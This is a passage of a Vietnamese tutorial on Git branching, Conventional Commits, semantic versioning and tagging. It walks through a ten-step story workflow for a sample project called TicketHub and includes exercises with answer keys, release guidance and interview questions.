`-SNAPSHOT` là quy ước của **Maven** (không thuộc SemVer): "bản đang phát triển, chưa phát hành, có thể thay đổi". Quy trình thường gặp: `0.1.0-SNAPSHOT` → phát hành `0.1.0` → chuyển sang `0.2.0-SNAPSHOT` để làm tiếp.

### 5.3. "API công khai" của TicketHub là gì?

SemVer chỉ có nghĩa khi bạn xác định được **cái gì là cam kết với người dùng**. Với một CLI như TicketHub M0:

| Là API công khai | Ví dụ thay đổi phá vỡ |
|---|---|
| Tên lệnh, tên tùy chọn | Đổi `hold` thành `reserve` |
| Định dạng output mà script có thể đọc | Đổi cột in ra của `seat map` |
| Định dạng file `save`/`load` (DOC-03) | File JSON cũ không `load` được nữa |
| Mã thoát (exit code) | Lỗi nghiệp vụ trả mã khác |

Còn tên class Java, cách chia package **không** phải API công khai của một CLI (không ai `import` chúng). Đổi chúng là `refactor`, không phải thay đổi phá vỡ. Từ M3 trở đi, khi có REST API, API công khai sẽ là các endpoint và định dạng JSON ([G4.01](../gd4-backend/01-rest-api.md)).

### 5.4. Từ commit tới số phiên bản, từng bước

Thuật toán (ADR-0001, mục "Phiên bản"):

1. Lấy mọi commit từ tag gần nhất tới `HEAD`.
2. Có `!` hoặc `BREAKING CHANGE` → tăng MAJOR (khi đã ≥ 1.0.0).
3. Ngược lại, có `feat` → tăng MINOR.
4. Ngược lại, có `fix` hoặc `perf` → tăng PATCH.
5. Chỉ có `docs`, `test`, `refactor`, `build`, `ci`, `chore`, `style` → **không cần phát hành** (người dùng không thấy gì khác).

Chạy thử trên repo thử có tag `v0.1.0` và bốn commit sau đó:

```bash
git describe --tags
```
```
v0.1.0-4-gaeed7e9
```

Đọc: "tag gần nhất là `v0.1.0`, đã đi thêm **4** commit, đang ở commit `aeed7e9`" (chữ `g` là viết tắt của git).

```bash
git log v0.1.0..HEAD --format='%s'
```
```
perf(seat): use heap for hold expiry (#43)
feat(cli): add seat map command (#42)
docs: add contributing guide (#41)
fix(seat): print correct row letters (#40)
```

Có `feat`, không có `!` → **`v0.2.0`** (MINOR tăng, PATCH về 0). Vì squash merge, mỗi dòng là một PR: danh sách này **gần như chính là CHANGELOG**.

Kiểm nhanh bằng lệnh:

```bash
git log v0.1.0..HEAD --format='%s' | grep -E '^[a-z]+(\([a-z0-9-]+\))?!:'   # có thay đổi phá vỡ? (không in gì = không)
git log v0.1.0..HEAD --format='%s' | grep -cE '^feat'                       # 1
```

Lưu ý: lệnh `grep` đầu chỉ bắt `!` trong dòng đầu. `BREAKING CHANGE:` nằm ở footer thì phải tìm trong cả message: `git log v0.1.0..HEAD --format='%B' | grep '^BREAKING CHANGE'`.

**Còn thay đổi phá vỡ khi đang ở `0.y.z`?** ADR-0001 chỉ nói MAJOR tăng "sau khi đạt 1.0.0", không nói rõ làm gì trước đó. Đặc tả SemVer cho phép mọi thứ thay đổi ở `0.y.z`. Quy ước phổ biến là: ở `0.y.z`, thay đổi phá vỡ thì tăng **MINOR** (`0.3.2` → `0.4.0`), để `1.0.0` dành cho lúc bạn chủ động tuyên bố API ổn định. Đây là quyết định nên **ghi ra** (trong CONTRIBUTING ở DOC-02 hoặc bổ sung ADR), không nên để mỗi lần release tự đoán.

### 5.5. Tag: đánh dấu một bản phát hành

```bash
git tag -a v0.1.0 -m "TicketHub M0"      # tag có chú thích (annotated)
git push origin v0.1.0
```
```
 * [new tag]         v0.1.0 -> v0.1.0
```

Hook `pre-push` không chặn (tag bị bỏ qua, mục 3.4). Tag có chú thích là một **object riêng** ([G1.01](01-git-co-ban.md) mục 4.2):

```bash
git cat-file -t v0.1.0      # tag
git cat-file -p v0.1.0
```
```
object 187805750ac116e273c08f644da9f1030d071440
type commit
tag v0.1.0
tagger Hoc Vien <hocvien@example.com> 1798703660 +0700

TicketHub M0
```

| | Tag có chú thích (`-a`) | Tag nhẹ (không `-a`) |
|---|---|---|
| Bản chất | Object `tag` có người tạo, thời gian, lời nhắn (ký số được) | Chỉ là ref trỏ thẳng vào commit, như một nhánh không bao giờ dời |
| Dùng cho | **Bản phát hành** | Đánh dấu tạm, cá nhân |
| `git describe` mặc định | Dùng | Bỏ qua (cần `--tags`) |

Tag **không tự đi theo** `git push` thường. Phải đẩy riêng (`git push origin v0.1.0`), hoặc dùng `git push --follow-tags` (đẩy kèm các tag có chú thích trỏ vào commit đang đẩy).

---

## 6. Quy trình trọn vẹn một story trong TicketHub

Lấy ví dụ **SEAT-03 · Giữ ghế có thời hạn (TTL)**. Các bước 3–5 và 10 đã được chạy thử trong repo thử (một bare repo đóng vai GitHub, có chép hook và script của TicketHub sang), kết quả in ra là thật. Các bước trên GitHub (1, 6–9) mô tả theo cấu hình repo trong ADR-0001 và `README.md`.

```
 1. Issue + board ──► 2. Nhánh từ main ──► 3. Commit (hook) ──► 4. Rebase lên origin/main
                                                                        │
 8. Squash merge ◄── 7. Tự review ◄── 6. CI: verify + PR title ◄── 5. Push (hook) + mở PR
      │
      ▼
 9. Issue đóng, thẻ sang Done ──► 10. Dọn máy
```

**Bước 1: chọn việc.** Trên Project board, chọn thẻ ở cột **Ready** (đã đạt Definition of Ready: mô tả rõ, có acceptance criteria, đã ước lượng), chuyển sang **In Progress**. Mỗi story là một issue tạo từ template `story.yml` (tiêu đề dạng `[SEAT-03] Giữ ghế có thời hạn (TTL)`). Giả sử issue số **#12**.

**Bước 2: tạo nhánh từ `main` mới nhất.**

```bash
git switch main
git pull                                  # tua nhanh (pull.ff only, G1.01 mục 6.4)
git switch -c feat/SEAT-03-hold-seat-ttl
```

Tên nhánh theo mục 3.4. (Có thể dùng `gh issue develop 12 --name feat/SEAT-03-hold-seat-ttl --checkout` để GitHub CLI tạo nhánh và liên kết nó với issue; tùy chọn, không bắt buộc.)

**Bước 3: làm việc và commit nhỏ.** Hook `commit-msg` kiểm từng message:

```
$ git commit -m "Added hold"
✗ Commit message không đúng Conventional Commits: sai định dạng
  Nhận được: "Added hold"
  ...
$ git commit -m "feat(seat): add hold entity"
[feat/SEAT-03-hold-seat-ttl 537464c] feat(seat): add hold entity
 1 file changed, 1 insertion(+)
$ git commit -m "test(seat): cover hold expiry"
```

Mỗi commit một ý, chạy `./mvnw verify` trước khi commit những thay đổi quan trọng ([G1.04](04-maven.md)).

**Bước 4: cập nhật nhánh trước khi mở PR** ([G1.02](02-git-nang-cao.md) mục 14.1):

```bash
git fetch
git rebase origin/main
./mvnw verify
```

**Bước 5: push và mở PR.** Hook `pre-push` kiểm tên nhánh:

```
$ git push -u origin feature/hold
✗ Tên nhánh "feature/hold" sai quy ước.
...
$ git branch -m feat/SEAT-03-hold-seat-ttl
$ git push -u origin feat/SEAT-03-hold-seat-ttl
 * [new branch]      feat/SEAT-03-hold-seat-ttl -> feat/SEAT-03-hold-seat-ttl
branch 'feat/SEAT-03-hold-seat-ttl' set up to track 'origin/feat/SEAT-03-hold-seat-ttl'.
```

Mở PR (trên web, hoặc GitHub CLI):

```bash
gh pr create --title "feat(seat): add seat hold with TTL" --body-file pr-body.md
```

Thân PR theo `.github/pull_request_template.md`: `Story: SEAT-03`, **`Closes #12`**, "Thay đổi gì và vì sao", "Cách kiểm tra", bảng **Thuật toán & độ phức tạp** (bắt buộc với epic SEAT), checklist tự review. Mở PR thì thẻ trên board sang **Review**.

`Closes #12` là **từ khóa đóng issue** của GitHub (các từ tương đương: `close`, `closes`, `closed`, `fix`, `fixes`, `fixed`, `resolve`, `resolves`, `resolved`). Nó chỉ có tác dụng khi PR gộp vào **nhánh mặc định** (`main`).

**Bước 6: CI chạy hai workflow.**

| Workflow | Job | Kiểm | Ruleset bắt buộc? |
|---|---|---|---|
| `ci.yml` | `Build & verify (JDK 25)` | `./mvnw verify`: compile, test, coverage, format, lint | Có (ghi trong ADR) |
| `pr-title.yml` | `Conventional PR title` | Tiêu đề PR | Theo cài đặt ruleset của repo |

Xem trạng thái từ terminal: `gh pr checks --watch`. Đỏ thì đọc log, sửa, push thêm commit (hoặc rebase rồi `pushf`). Mỗi lần push, CI chạy lại; lần chạy cũ bị hủy nhờ khóa `concurrency` trong workflow.

**Bước 7: tự review.** Đọc lại diff trên trang PR như đọc code người khác, đi qua checklist trong template ([G1.10](10-code-review.md)). Mở tab "Commits" xem lịch sử nhánh có dễ đọc không.

**Bước 8: squash merge.** Nút "Squash and merge" (hoặc `gh pr merge --squash --delete-branch`). GitHub tạo **một** commit trên `main`:

```
feat(seat): add seat hold with TTL (#36)
```

Tiêu đề lấy từ tiêu đề PR, GitHub thêm số PR. Ruleset cho phép vì: có PR, CI xanh, nhánh đã chứa `main` mới nhất, lịch sử thẳng. Nhánh trên GitHub tự xóa.

**Bước 9: tự động hóa sau merge.** `Closes #12` đóng issue; workflow của Project board chuyển thẻ sang **Done**.

**Bước 10: dọn máy** (đã chạy thử, [G1.02](02-git-nang-cao.md) mục 14.3):

```bash
git switch main
git pull
git fetch --prune
git branch -D feat/SEAT-03-hold-seat-ttl
```
```
* 1878057 feat(seat): add seat hold with TTL (#36)      ← main
* c3acef7 chore: add commit hooks
```

Ở mỗi bước, chú ý **ai kiểm tra**: bạn (bước 1, 7), hook trên máy (3, 5), CI và ruleset trên GitHub (6, 8), tự động hóa của GitHub (9). Quy trình tốt là quy trình mà lỗi bị chặn **sớm nhất có thể**, và có **ít nhất một lớp** không ai bỏ qua được.

---

## 7. Luyện tập

**Quy tắc tự học:** kẹt quá 20 phút thì mở gợi ý; vẫn kẹt mới mở lời giải.

### Bài 1: viết commit message

Viết dòng đầu (và footer nếu cần) cho:

1. Thêm lệnh `seat map` in sơ đồ ghế.
2. Sửa lỗi: sau hàng `Z`, CLI in ký tự `[` thay vì `AA`.
3. Nâng picocli lên 4.7.8.
4. Đổi tên lệnh `hold` thành `reserve`; script cũ gọi `hold` sẽ hỏng.
5. Tách class `SeatMap` ra khỏi `Event`, hành vi không đổi.
6. Thêm test cho trường hợp hai khách giữ cùng ghế.
7. Bật cache Maven trong GitHub Actions.

<details>
<summary>🔑 Đáp án gợi ý</summary>

1. `feat(cli): add seat map command`
2. `fix(cli): print AA after row Z` (thân commit nên giải thích nguyên nhân, ví dụ `'Z' + 1` là `'['` trong bảng mã)
3. `build(deps): bump picocli to 4.7.8`
4. `feat(cli)!: rename hold command to reserve` kèm footer `BREAKING CHANGE: the hold command is now called reserve; update scripts that call hold.`
5. `refactor(domain): extract SeatMap from Event`
6. `test(seat): cover concurrent hold on same seat`
7. `ci: cache maven repository`

Có thể chọn scope khác (`seat` thay vì `cli`), miễn là nhất quán trong project.

</details>

### Bài 2: làm "máy chấm"

Không chạy script, đoán `scripts/check-commit-msg.sh` cho qua (✅) hay chặn (❌):

1. `fix(booking): Reject confirm on expired hold`
2. `fix(booking): reject confirm on expired hold`
3. `perf: speed up seat lookup.`
4. `chore(deps-dev): bump junit`
5. `feat(seat)!: drop legacy hold format`
6. `docs(README): fix typo`
7. `Revert "feat(seat): add seat hold with TTL (#36)"`
8. `feat(seat): added hold expiry`

Sau đó **chạy thật** để kiểm: chép `scripts/check-commit-msg.sh` của TicketHub vào thư mục nháp, ghi từng dòng vào file rồi chạy `bash check-commit-msg.sh msg.txt; echo $?`.

<details>
<summary>🔑 Đáp án</summary>

1. ❌ chữ đầu mô tả viết HOA. 2. ✅. 3. ❌ chấm cuối. 4. ✅ (scope có gạch ngang). 5. ✅. 6. ❌ scope `README` viết HOA. 7. ✅ (prefix `Revert "` được bỏ qua). 8. ✅ **qua**, dù sai thể mệnh lệnh: script không hiểu ngữ pháp (mục 4.4). Đúng ra phải là `feat(seat): add hold expiry`.

</details>

### Bài 3: tính phiên bản

1. Bản hiện tại `v0.3.2`. Sau đó có `fix`, `feat`, `docs`. Phiên bản tiếp theo?
2. Bản hiện tại `v1.4.2`. Sau đó có `fix`, `feat(api)!: remove v1 holds`. Tiếp theo?
3. Bản hiện tại `v1.4.2`. Sau đó chỉ có `docs`, `test`, `ci`. Tiếp theo?
4. Bản hiện tại `v2.0.0`. Sau đó có `perf`. Tiếp theo?
5. Sắp xếp tăng dần: `1.0.0`, `1.0.0-rc.1`, `1.0.0-beta.11`, `1.0.0-beta.2`, `0.9.9`, `1.0.0+build.5`.

<details>
<summary>🔑 Đáp án</summary>

1. `v0.4.0` (có `feat` → MINOR, PATCH về 0).
2. `v2.0.0` (có `!`, đã ≥ 1.0.0 → MAJOR, MINOR và PATCH về 0).
3. Không cần phát hành. Nếu vẫn muốn đánh dấu, không có lý do tăng số nào theo SemVer.
4. `v2.0.1` (`perf` → PATCH theo ADR-0001).
5. `0.9.9 < 1.0.0-beta.2 < 1.0.0-beta.11 < 1.0.0-rc.1 < 1.0.0 = 1.0.0+build.5`. `beta.2 < beta.11` vì so như số. Build metadata bị bỏ qua khi so thứ tự, nên `1.0.0+build.5` **ngang hàng** `1.0.0`.

</details>

### Bài 4: diễn tập quy trình trên repo thử

Mô phỏng mục 6 mà không cần GitHub:

1. Tạo bare repo `github.git`, clone ra `tickethub`.
2. Chép `.githooks/` và `scripts/check-commit-msg.sh` của TicketHub vào, commit với message `chore: add commit hooks`, push `main`.
3. `git config core.hooksPath .githooks`.
4. Làm story giả `feat/SEAT-03-hold-seat-ttl` với 2 commit. Thử cố ý một message sai và một tên nhánh sai, quan sát hook chặn.
5. Clone thêm một bản `server` từ `github.git` để đóng vai GitHub bấm nút: `git merge --squash origin/feat/SEAT-03-hold-seat-ttl`, commit `feat(seat): add seat hold with TTL (#36)`, push `main`, rồi `git push origin --delete feat/SEAT-03-hold-seat-ttl`.
6. Quay về `tickethub`, dọn dẹp như bước 10.

Kết quả mong đợi: `git log --oneline --graph --all` ở `tickethub` chỉ còn hai dòng thẳng: commit squash và `chore: add commit hooks`; `git branch -d` ở bước 6 báo `not fully merged` trước khi bạn dùng `-D`.

<details>
<summary>💡 Gợi ý</summary>

- Ở bản `server`, hook chưa được bật (chưa đặt `core.hooksPath`), nên commit squash không bị kiểm; vẫn nên viết đúng quy ước.
- Trên Windows, chạy tất cả trong Git Bash để hook (script bash) chạy được.
- Nếu push từ `tickethub` bị chặn bởi chính hook với nhánh `main`: xem lại, hook bỏ qua `main`, nên lỗi nằm chỗ khác (đọc thông báo).

</details>

---

## 8. Áp dụng vào TicketHub

### 8.1. INF-02 đã xong, bạn cần duy trì gì?

INF-02 đã có ADR-0001, hai hook, script và workflow. Phần **của bạn** mỗi ngày:

- Bật `core.hooksPath` trên mọi bản clone (máy bàn, laptop).
- Tiêu đề PR là câu quan trọng nhất bạn viết trong một story: nó vĩnh viễn nằm trên `main` và trong CHANGELOG.
- Khi một quy tắc gây khó chịu lặp đi lặp lại (ví dụ cần loại nhánh `revert/`), **đừng `--no-verify` cho qua**: sửa quy ước bằng một PR có lý do, cập nhật ADR (hoặc viết ADR mới thay thế). Quy ước là code, cũng phải được review.

### 8.2. DOC-02: CONTRIBUTING.md

Acceptance criteria: "Quy ước nhánh, commit, PR, Definition of Done". Các quyết định bạn phải đưa ra khi viết (đừng chỉ chép lại ADR):

| Quyết định | Phương án | Gợi ý cân nhắc |
|---|---|---|
| CONTRIBUTING lặp lại hay trỏ tới ADR? | Chép toàn bộ / tóm tắt + link | Tóm tắt + link: một nguồn sự thật, tránh hai nơi lệch nhau |
| Có ghi luật "thay đổi phá vỡ ở `0.y.z` tăng MINOR"? | Có / để ADR mới | ADR-0001 chưa nói rõ (mục 5.4); ghi ra để DOC-04 không phải đoán |
| Hướng dẫn cài đặt máy mới | Liệt kê lệnh `git config` (G1.01 mục 11.1) + `core.hooksPath` | Người mới cần chạy được ngay trong 5 phút |
| Quy trình story | Sơ đồ 10 bước mục 6 | Ghi rõ bước nào có máy kiểm tra |

### 8.3. DOC-04: release `v0.1.0`

Acceptance criteria: tag `v0.1.0`, GitHub Release, `CHANGELOG.md`. Các quyết định:

1. **Version trong `pom.xml`.** Hiện là `0.1.0-SNAPSHOT`. Trình tự hợp lý: một PR đổi thành `0.1.0` → merge → tag `v0.1.0` trên commit đó → PR tiếp theo đổi thành `0.2.0-SNAPSHOT`. Vì sao không tag trên commit còn `-SNAPSHOT`? Vì bản build từ tag sẽ tự nhận mình "chưa phát hành".
2. **Tag trên commit nào?** Commit squash cuối cùng trên `main` đã qua CI. Dùng tag có chú thích (`-a`).
3. **CHANGELOG viết tay hay sinh tự động?** Ở M0, một lần release, viết tay từ `git log --format='%s'` là đủ và học được nhiều hơn. Theo định dạng *Keep a Changelog* (keepachangelog.com): nhóm theo `Added` (`feat`), `Fixed` (`fix`), `Changed`..., viết cho **người dùng** đọc, không chép nguyên message. Công cụ tự động (như release-please, semantic-release) đáng cân nhắc khi release thường xuyên; ghi lại trong retro M0 nếu muốn thử ở M1.
4. **Commit `docs`, `test`, `ci` có vào CHANGELOG không?** Thường là không: người dùng không thấy chúng.

Kiểm tra trước khi tag:

| Kiểm tra | Lệnh |
|---|---|
| Đang ở `main` mới nhất, sạch | `git switch main && git pull && git status` |
| CI xanh trên commit đó | `gh run list --branch main --limit 1` hoặc tab Actions |
| Version trong `pom.xml` đúng | `grep -m1 '<version>' pom.xml` (dòng đầu tiên là version của project) |
| Danh sách thay đổi | `git log --oneline` (lần release đầu chưa có tag trước) |

<details>
<summary>📄 Mẫu CHANGELOG (chỉ mở sau khi tự viết bản của mình)</summary>

```markdown
# Changelog

Định dạng theo [Keep a Changelog](https://keepachangelog.com/),
đánh số theo [Semantic Versioning](https://semver.org/).

## [0.1.0] - 2027-01-xx

### Added
- Lệnh `event create` và `seat map`: tạo sự kiện và xem sơ đồ ghế.
- Giữ ghế có thời hạn 10 phút; quá hạn ghế tự trả lại.
- Xác nhận đặt vé và hủy vé.

### Fixed
- In đúng chữ hàng sau `Z` (`AA`, `AB`...).
```

Nội dung cụ thể phụ thuộc story bạn đã làm xong. Điều cần giữ: viết cho người dùng, nhóm theo loại, có ngày, có link tới so sánh hai tag nếu muốn.

</details>

### 8.4. Ghi chú cho PR và ADR

- Đổi quy ước (thêm loại nhánh, đổi giới hạn 72 ký tự, luật SemVer ở `0.y.z`) → PR loại `docs` hoặc `chore`, sửa **cả** ADR, script, hook trong cùng PR để không lệch.
- Quyết định lớn ngược ADR-0001 (ví dụ chuyển sang GitFlow ở M5 vì phải giữ bản cũ) → **ADR mới** đánh dấu "thay thế ADR-0001", không sửa lén ADR cũ. ADR là nhật ký quyết định, không phải tài liệu "phiên bản mới nhất".

---

## 9. Sai lầm hay gặp

| Sai lầm | Vì sao sai | Cách đúng |
|---|---|---|
| Chọn GitFlow "vì nghe chuyên nghiệp" | Thêm nhánh sống lâu, merge hai chiều cho một bối cảnh không cần | Chọn theo bối cảnh: số người, cách phát hành, có giữ bản cũ không |
| Nhánh sống quá 3 ngày "cho xong hẳn" | Conflict tăng nhanh hơn thời gian | Chia story, rebase hằng ngày, feature flag khi cần |
| Một commit vừa `feat` vừa `refactor` | Không phân loại được, khó revert riêng | Tách hai commit |
| `feat` cho thay đổi chỉ trong test | Làm phiên bản tăng MINOR vô lý | `test` |
| Thay đổi phá vỡ không đánh dấu `!` | Người dùng nâng cấp và bị hỏng bất ngờ | `!` + footer `BREAKING CHANGE:` |
| Tin "hook cho qua = message tốt" | Script chỉ kiểm hình thức | Tự đọc lại: đúng loại? thể mệnh lệnh? nói vì sao? |
| Commit với `--no-verify` thành thói quen | Hook thành vô nghĩa | Chỉ dùng cho commit tạm sẽ gộp trước khi push |
| Chăm chút commit nhánh, viết tiêu đề PR qua loa | Tiêu đề PR mới là thứ lên `main` | Viết tiêu đề PR cẩn thận nhất, ≤ 65 ký tự |
| Tự viết `(#12)` vào tiêu đề PR | GitHub thêm lần nữa: `(#12) (#12)` | Để GitHub tự thêm |
| Quên `Closes #12` trong thân PR | Issue không tự đóng, board không sang Done | Template có sẵn dòng `Closes #` |
| Tag trên commit còn `-SNAPSHOT` | Bản phát hành tự nhận là chưa phát hành | Đổi version, merge, rồi tag |
| Quên push tag | Release trên GitHub không có tag để gắn | `git push origin v0.1.0` hoặc `--follow-tags` |
| Lên `1.0.0` quá sớm "cho đẹp" | Từ đó mọi thay đổi phá vỡ phải tăng MAJOR | Ở `0.y.z` tới khi chủ động tuyên bố API ổn định |

---

## 10. Câu hỏi phỏng vấn

<details>
<summary><b>Q1.</b> So sánh GitFlow và trunk-based development. Bạn chọn cái nào cho dự án của mình, vì sao?</summary>

GitFlow có `main` (bản phát hành) và `develop` (tích hợp) sống lâu, cộng `feature/*`, `release/*`, `hotfix/*`; hợp khi phải duy trì nhiều bản đã phát hành và release theo đợt, đổi lại nhiều merge hai chiều và tích hợp chậm. Trunk-based tích hợp vào một nhánh chính ít nhất hằng ngày, nhánh rất ngắn hoặc không có, dựa vào CI mạnh và feature flag; hợp với phần mềm deploy liên tục. Dự án của tôi (một người, chưa phát hành, `main` có ruleset bắt PR, CI và lịch sử thẳng) chọn trunk-based với nhánh ngắn, PR và squash merge, ghi trong ADR kèm điều kiện xem lại: khi có từ 3 người hoặc phải giữ nhiều bản song song.

</details>

<details>
<summary><b>Q2.</b> Conventional Commits mang lại gì ngoài "message đẹp"?</summary>

Message máy đọc được, nên: (1) tự sinh CHANGELOG nhóm theo loại; (2) tự tính phiên bản SemVer (`feat` → MINOR, `fix` → PATCH, `!`/`BREAKING CHANGE` → MAJOR); (3) lọc lịch sử (`git log --grep '^fix'`) khi tìm bản sửa để cherry-pick; (4) buộc mỗi commit một ý, vì một commit không thể vừa `feat` vừa `refactor`. Giá phải trả: phải có công cụ kiểm (hook, CI) và kỷ luật chọn đúng loại, vì máy chỉ kiểm hình thức.

</details>

<details>
<summary><b>Q3.</b> Phiên bản hiện tại 1.4.2. Có commit <code>fix</code> và <code>feat(api)!: ...</code>. Phiên bản tiếp theo? Nếu bản hiện tại là 0.4.2 thì sao?</summary>

`2.0.0`: thay đổi phá vỡ ở bản ≥ 1.0.0 tăng MAJOR, MINOR và PATCH về 0. Với `0.4.2`, SemVer coi `0.y.z` là chưa ổn định, "mọi thứ có thể đổi"; quy ước phổ biến là tăng MINOR thành `0.5.0`, nhưng đó là quy ước của team, cần ghi ra (ví dụ trong ADR hoặc CONTRIBUTING).

</details>

<details>
<summary><b>Q4.</b> Vì sao team dùng squash merge lại kiểm tiêu đề PR trên CI thay vì kiểm từng commit?</summary>

Vì với squash merge, các commit trên nhánh bị gộp lại và không lên nhánh chính; commit trên `main` lấy message từ tiêu đề PR. Hook phía client (commit-msg) bỏ qua được và phụ thuộc mỗi người tự bật, nên lớp không bỏ qua được phải ở server, và phải kiểm đúng thứ sẽ vào lịch sử: tiêu đề PR. Kèm một chi tiết bảo mật: tiêu đề PR phải truyền vào script qua biến môi trường, không chèn trực tiếp vào lệnh shell, để tránh script injection.

</details>

<details>
<summary><b>Q5.</b> Hook phía client có đáng làm không, khi ai cũng bỏ qua được bằng <code>--no-verify</code>?</summary>

Có, vì mục đích của nó là **phản hồi sớm**: báo lỗi ngay lúc commit/push trên máy, trong vài mili giây, thay vì vài phút sau trên CI hoặc lúc review. Nó không phải hàng rào bảo mật; hàng rào thật là kiểm tra phía server (CI bắt buộc, ruleset). Thiết kế tốt dùng **cùng một script** cho cả hai lớp để không lệch quy tắc, như `check-commit-msg.sh` dùng cho cả hook và workflow.

</details>

---

## 11. Ôn tập

### 11.1. Tóm tắt (đọc lại sau 1 ngày)

- Nhánh càng sống lâu, gộp càng đau. Chiến lược nhánh là cách cân giữa tích hợp thường xuyên và giữ nhánh chính ổn định.
- GitFlow: `main` + `develop` + `feature`/`release`/`hotfix`, hợp với phát hành theo đợt, giữ nhiều bản. Trunk-based/GitHub Flow: một nhánh chính, nhánh ngắn, CI mạnh, hợp với phát hành liên tục.
- TicketHub (ADR-0001): trunk-based, nhánh `<type>/<STORY-ID>-<mô-tả>` sống ≤ 3 ngày, rebase lên `main`, PR, squash merge. Xem lại khi ≥ 3 người hoặc phải giữ nhiều bản.
- Conventional Commits: `type(scope)!: mô tả`, thân nói vì sao, footer `Refs #`, `BREAKING CHANGE:`. TicketHub: 11 loại, chữ thường, mệnh lệnh, không chấm cuối, ≤ 72 ký tự.
- Ba lớp kiểm: hook `commit-msg`, hook `pre-push` (bỏ qua được), workflow `pr-title.yml` + CI `verify` (không bỏ qua được). Script chỉ kiểm hình thức.
- SemVer: MAJOR phá vỡ, MINOR thêm, PATCH sửa; `0.y.z` chưa ổn định; pre-release thấp hơn bản chính; build metadata không tính khi so. Tính phiên bản từ `git log <tag>..HEAD`.
- Một story: issue → nhánh → commit → rebase → push → PR (`Closes #`) → CI → tự review → squash merge → Done → dọn máy.

### 11.2. Flashcard (ôn sau 1 tuần, che cột phải)

| Hỏi | Đáp |
|---|---|
| Vì sao GitFlow phải gộp `hotfix` vào cả `main` và `develop`? | Để bản sửa không bị mất ở lần release sau từ `develop` |
| Điều kiện xem lại ADR-0001? | Từ 3 người trở lên, hoặc phải duy trì nhiều bản phát hành song song |
| `style/INF-03-format` có qua hook `pre-push` không? | Không: `style` là loại commit, không phải loại nhánh |
| Hook `pre-push` xử lý tag thế nào? | Bỏ qua |
| Script kiểm phần nào của commit message? | Chỉ dòng đầu không rỗng, không phải chú thích |
| Message nào script cố ý cho qua? | `Merge `, `Revert "`, `fixup! `, `squash! `, `amend! ` |
| Vì sao truyền tiêu đề PR qua `env` trong workflow? | Tránh script injection |
| `feat` + `fix` từ `v0.3.2`? | `v0.4.0` |
| `1.0.0+build.5` so với `1.0.0`? | Ngang nhau (build metadata bị bỏ qua) |
| Tag có chú thích khác tag nhẹ thế nào? | Là object riêng có người tạo, thời gian, lời nhắn; tag nhẹ chỉ là ref |
| Dòng nào trong thân PR làm issue tự đóng? | `Closes #<số issue>` (khi gộp vào nhánh mặc định) |

### 11.3. Tự giải thích (Feynman, sau 1 tháng)

Không nhìn bài, giải thích cho một người quản lý không biết code: **"Vì sao team mình bắt mọi người viết commit theo mẫu `feat(...)`, `fix(...)`, và vì sao số phiên bản lần này là 0.2.0 chứ không phải 0.1.1?"** Nếu bạn dùng được hình ảnh "số phiên bản là lời hứa, như chuẩn ổ cắm điện", bạn đã hiểu bài.

### 11.4. Luyện thêm

- Đọc 20 commit gần nhất của một dự án mã nguồn mở lớn dùng Conventional Commits (ví dụ repo `angular/angular` trên GitHub) và tự phân loại xem phiên bản tiếp theo sẽ tăng số nào.
- Đọc lại ADR-0001 và viết thử một ADR **giả định** cho tình huống "TicketHub ở M5 phải giữ song song bản 1.x và 2.x": bạn sẽ đổi gì, giữ gì?

## Đọc thêm

- Conventional Commits 1.0.0: https://www.conventionalcommits.org/ (đặc tả đầy đủ và phần FAQ).
- Semantic Versioning 2.0.0: https://semver.org/ (đặc biệt mục 9–11 về pre-release, build metadata, thứ tự; và phần FAQ).
- Vincent Driessen, "A successful Git branching model" (nvie.com, 2010), đọc cả ghi chú năm 2020 ở đầu bài.
- trunkbaseddevelopment.com: các biến thể trunk-based, feature flag, branch by abstraction.
- Nicole Forsgren, Jez Humble, Gene Kim, *Accelerate* (2018): phần về trunk-based development và continuous integration.
- *Pro Git* (bản 2): mục 3.4 "Branching Workflows", 5.1 "Distributed Workflows", 2.6 "Tagging", 8.3 "Git Hooks".
- GitHub Docs: "Linking a pull request to an issue" (từ khóa đóng issue), "About merge methods on GitHub".
- Keep a Changelog: https://keepachangelog.com/
